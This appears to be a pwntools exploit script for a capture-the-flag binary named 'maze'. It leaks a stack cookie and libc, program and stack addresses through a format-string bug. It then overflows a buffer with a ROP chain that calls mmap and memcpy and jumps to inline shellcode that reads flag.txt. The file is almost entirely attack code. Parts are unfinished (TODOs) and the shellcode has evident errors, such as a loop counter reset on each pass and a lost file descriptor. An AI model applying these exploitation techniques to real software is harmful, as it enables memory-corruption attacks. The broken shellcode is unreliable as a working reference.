#!/usr/bin/env python3

from pwn import *

LEAK1_OFFSET = 0x2491   # program
LEAK2_OFFSET = 0x244160 # libc
LEAK3_OFFSET = 680      # stack

OFFSET_MMAP    = 0x00001280
GADGET_POP_RDI = 0x00001c56
GADGET_POP_RSI = 0x000024b1

GADGET_LIBC_POP_RCX       = 0x0009f822
GADGET_LIBC_CLEAR_EAX_R9D = 0x000c9ccf
GADGET_LIBC_POP_RDX_POP2  = 0x000bfa9d
OFFSET_LIBC_MEMCPY        = 0x000BEC40


context(arch='amd64', os='linux')

r = process('./maze', level='info')

r.recvline_contains('YOU ARE IN A MAZE OF TWISTY LITTLE SOCKETS, ALL ALIKE.')

# Find buffer size
"""
r.sendline('SHOUT %x')
payload = b''
payload += b'A'*511
r.sendline(payload)
"""

# Find stack cookie offset
"""
payload = b''
payload += b'SHOUT '
#payload += b'%x.'
for i in range(10):
    #payload += b'%%%d$llx.' % (i+136+17)
    payload += b'%%%d$llx.' % (i+100)
r.sendline(payload)
r.recvline()
r.recvline()
r.recvline()
"""

# Leak addresses
r.sendline('SHOUT %106$016llx.%153$016llx.%114$016llx.%109$016llx')
r.recvline_contains('YOU HEAR AN ECHO')
r.recvline()
r.recvline()
stack_cookie, libc_address, program_address, stack_address = [int(x, 16) for x in r.recvline().decode('ascii').strip().split('.')]
program_base = program_address - LEAK1_OFFSET
libc_base = libc_address - LEAK2_OFFSET
stack_payload_addr = stack_address - LEAK3_OFFSET
log.info('Cookie: %x', stack_cookie)
log.info('Program: %x', program_base)
log.info('Libc: %x', libc_base)
log.info('RSP: %x', stack_payload_addr)


shellcode = ''


shellcode = """
start:
jmp code
flagfile: .asciz "flag.txt"
fmtattack: .asciz "SHOUT %106$020llu.%153$020llu.%114$020llu.%109$020llu"
stack_cookie: .quad 0x1234123412341234
libc_base: .quad 0x2345234523452345
program_base: .quad 0x3456345634563456
stack_location: .quad 0x4567456745674567
code:
loop:
xor r8, r8
cmp r8, 1000
je flag

// Write fmt attack
mov rdi, r8
lea rsi, [rip+fmtattack]
mov rdx, 54
mov rax, SYS_write
syscall

// Read result
mov rdi, r8
lea rsi, [rip+0x1000]
mov rdx, 249
mov rax, SYS_read
syscall

// atoi()
mov rbx, [rip+libc_base]
add rbx, 0x0000000000047730
lea rdi, [rip+0x1000+45]
call rbx

// TODO

inc r8
jmp loop

flag:
mov rax, 2
lea rdi, [rip+flagfile]
mov rsi, 0
mov rdi, rax
mov rax, SYS_read
lea rsi, [rip+flag_buf]
mov rdx, 20
syscall
mov rax, SYS_write
mov rdi, 1
lea rsi, [rip+flag_buf]
mov rdx, 20
syscall

flag_buf:


""".strip()


payload = b'ESCAPE '
#payload += asm('nop')*520 # TODO Add first half of shellcode here
payload += asm(shellcode)

print(len(payload), repr(payload))
assert len(payload) <= 520
payload = payload.ljust(520, b'B')
payload += p64(stack_cookie)
#payload += cyclic(100)
payload += b'B' * cyclic_find('oaaa', n=4)
# ROP start
# RDI, RSI, RDX, RCX, R8, R9

ropchain_offset = len(payload)

# mmap(0x10000, 0x1000, 7, 0x22, ???, 0)
payload += p64(program_base + GADGET_POP_RDI)
payload += p64(0x10000) # addr
payload += p64(program_base + GADGET_POP_RSI)
payload += p64(0x2000)  # size
payload += p64(libc_base + GADGET_LIBC_POP_RDX_POP2)
payload += p64(7) # prot
payload += p64(0) # pad
payload += p64(0) # pad
payload += p64(libc_base + GADGET_LIBC_POP_RCX)
payload += p64(0x22) # flags
payload += p64(libc_base + GADGET_LIBC_CLEAR_EAX_R9D)
payload += p64(program_base + OFFSET_MMAP)

# memcpy(0x1000, input, 0x1000)
payload += p64(program_base + GADGET_POP_RDI)
payload += p64(0x10000) # dst
payload += p64(program_base + GADGET_POP_RSI)
payload += p64(stack_payload_addr - ropchain_offset)  # src
payload += p64(libc_base + GADGET_LIBC_POP_RDX_POP2)
payload += p64(0x1000) # len
payload += p64(0) # pad
payload += p64(0) # pad
payload += p64(libc_base + OFFSET_LIBC_MEMCPY)

# shellcode()
payload += p64(0x10000 + len('ESCAPE ')) # jmp to shellcode

payload += asm('nop')*119 # TODO Add second half of shellcode here

assert len(payload) < 880

print(len(payload))

pause()
r.sendline(payload)

#r.recvline_contains('THE VOID STARES BACK AT YOU')
#r.sendline('ESCAPE')

r.interactive()
